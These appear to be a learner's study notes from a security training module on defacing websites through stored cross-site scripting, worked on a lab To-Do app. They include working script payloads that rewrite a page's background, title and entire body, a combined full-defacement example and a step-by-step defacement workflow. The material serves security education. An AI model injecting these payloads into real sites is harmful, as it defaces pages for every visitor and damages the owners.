# Defacing (via Stored XSS)

> Section notes: how XSS is used to deface a website, the key elements involved, and a full worked example.

---

## 1. Overview

- Now that we understand the **types of XSS** and **discovery methods**, we move to **exploitation**.
- Attack scope depends on the XSS type:
  - **Stored XSS** → most critical.
  - **DOM-based XSS** → less critical.
- **Defacing** = changing how a website looks for **anyone who visits it**.

### Why defacing matters
- Common for **hacker groups** to deface sites to **claim credit** for a hack.
- Example: hackers defaced the **UK NHS** website in **2018**.
- Impact: significant **media attention**, can affect a company's **investments and share price**, especially for **banks and tech firms**.
- Other vulnerabilities can also achieve defacement, but **Stored XSS is among the most used**.

---

## 2. Defacement Elements

- The goal is usually a **simple message** ("we hacked you"), not a polished design.

### Four key HTML/JS elements used to change a page's look

| Element | JavaScript Property |
|---|---|
| **Background Color** | `document.body.style.background` |
| **Background (image)** | `document.body.background` |
| **Page Title** | `document.title` |
| **Page Text** | `DOM.innerHTML` |

- Typically, **two or three** of these are combined.
- Can also **remove the vulnerable element**, making it harder to quickly reset the page.

---

## 3. Changing the Background

### Setup
- Reuse the **Stored XSS** lab (To-Do List app).

### Option A: Solid color (common for defacing — dark colors are typical)

```html
<script>document.body.style.background = "#141d2b"</script>
```

> Tip: `#141d2b` is the default Hack The Box background color. Any hex value or named color (e.g., `"black"`) works.

### Option B: Background image

```html
<script>document.body.background = "https://www.hackthebox.eu/images/logo-htb.svg"</script>
```

### Result
- Since this is a **Stored XSS**, the change is:
  - **Persistent** through page refreshes.
  - Visible to **anyone** who visits the page.

---

## 4. Changing the Page Title

```html
<script>document.title = 'HackTheBox Academy'</script>
```

- Uses the `document.title` JavaScript property.
- The new title replaces `2Do` in the **browser tab**.

---

## 5. Changing Page Text

### Basic: change one element's text

```javascript
document.getElementById("todo").innerHTML = "New Text"
```

### Using jQuery (more efficient, can target multiple elements at once)

> Requires the jQuery library to already be imported in the page.

```javascript
$("#todo").html('New Text');
```

### Full page takeover: replace the entire `<body>`

```javascript
document.getElementsByTagName('body')[0].innerHTML = "New Text"
```

- `document.getElementsByTagName('body')` selects all `<body>` elements.
- `[0]` selects the **first** one.
- This replaces the **entire visible content** of the page.

> Tip: Build and test your HTML code **locally first** to confirm it looks right before committing it to the final payload.

---

## 6. Worked Example: Full Defacement

### Step 1: Prepare the HTML message

```html
<center>
    <h1 style="color: white">Cyber Security Training</h1>
    <p style="color: white">by 
        <img src="https://academy.hackthebox.com/images/logo-htb.svg" height="25px" alt="HTB Academy">
    </p>
</center>
```

### Step 2: Minify it and wrap it in the XSS payload

```html
<script>document.getElementsByTagName('body')[0].innerHTML = '<center><h1 style="color: white">Cyber Security Training</h1><p style="color: white">by <img src="https://academy.hackthebox.com/images/logo-htb.svg" height="25px" alt="HTB Academy"> </p></center>'</script>
```

### Step 3: Inject it
- Add the payload to the vulnerable To-Do list.
- The HTML becomes **permanently part of the page source**, and the message shows for **everyone** who visits.

---

## 7. Combining Multiple Payloads

Using **three separate payloads**, you can fully deface a page:
1. Background color payload
2. Page title payload
3. Full body replacement payload

### Resulting page source

```html
<div></div><ul class="list-unstyled" id="todo"><ul>
<script>document.body.style.background = "#141d2b"</script>
</ul><ul><script>document.title = 'HackTheBox Academy'</script>
</ul><ul><script>document.getElementsByTagName('body')[0].innerHTML = '...SNIP...'</script>
</ul></ul>
```

### Important note on injection position
- The **original source code still exists**; injected payloads appear **at the end**.
- This works because the JavaScript runs and changes the page **after** it loads, regardless of where in the source the `<script>` tag sits.
- If the injection happens in the **middle** of the source, other scripts/elements added **after it** could affect the final result, so you'd need to **account for them**.
- To an ordinary visitor, though, the page simply **looks defaced**.

---

## 8. Defacement Workflow (Quick Reference)

1. Confirm the target has a **Stored XSS** vulnerability.
2. Decide on the message/look (usually simple, not polished).
3. Build and test the **HTML content** locally first.
4. Minify the HTML into a single line.
5. Inject payloads in order:
   - Background color/image
   - Page title
   - Full body `innerHTML` replacement
6. Verify persistence by **refreshing the page**.
7. Check the **page source** to confirm where payloads landed.

---

## 9. Key Takeaways

- Defacing changes a page's appearance for **all visitors**, typically via **Stored XSS**.
- Real-world defacements (e.g., NHS 2018) can cause **major reputational and financial impact**.
- Four core elements: **background color, background image, page title, page text**.
- `innerHTML` on `document.getElementsByTagName('body')[0]` lets you **replace the entire page body**.
- Multiple payloads can be **chained together** for a complete defacement.
- Injected scripts append to the **end of the source**, which can matter if other content loads after them.

---

## 10. Quick Recall (self-test)

- [ ] What are the four HTML/JS elements typically used in defacing?
- [ ] Why is Stored XSS especially suited to defacement attacks?
- [ ] What JavaScript property changes the browser tab title?
- [ ] How do you replace the entire visible body of a page via XSS?
- [ ] Why should you test your HTML locally before using it in a payload?
- [ ] Why might injection **position** in the source code matter?
- [ ] Name a real-world example of a website defacement.

---

## 11. To Revisit / Work On

- [ ] Redo the Stored XSS lab and apply the background color payload
- [ ] Try the background image payload and compare the look
- [ ] Change the page title and confirm it in the browser tab
- [ ] Build a custom HTML message and inject it via `innerHTML`
- [ ] Chain all three payloads together for a full defacement
- [ ] Inspect the page source afterward and note where each payload landed
- [ ] Experiment with injecting mid-source vs. end-of-source and observe differences
- [ ] Add before/after screenshots below

---

## 12. My Notes

<!-- Add your own observations, payloads tried, lab results, questions -->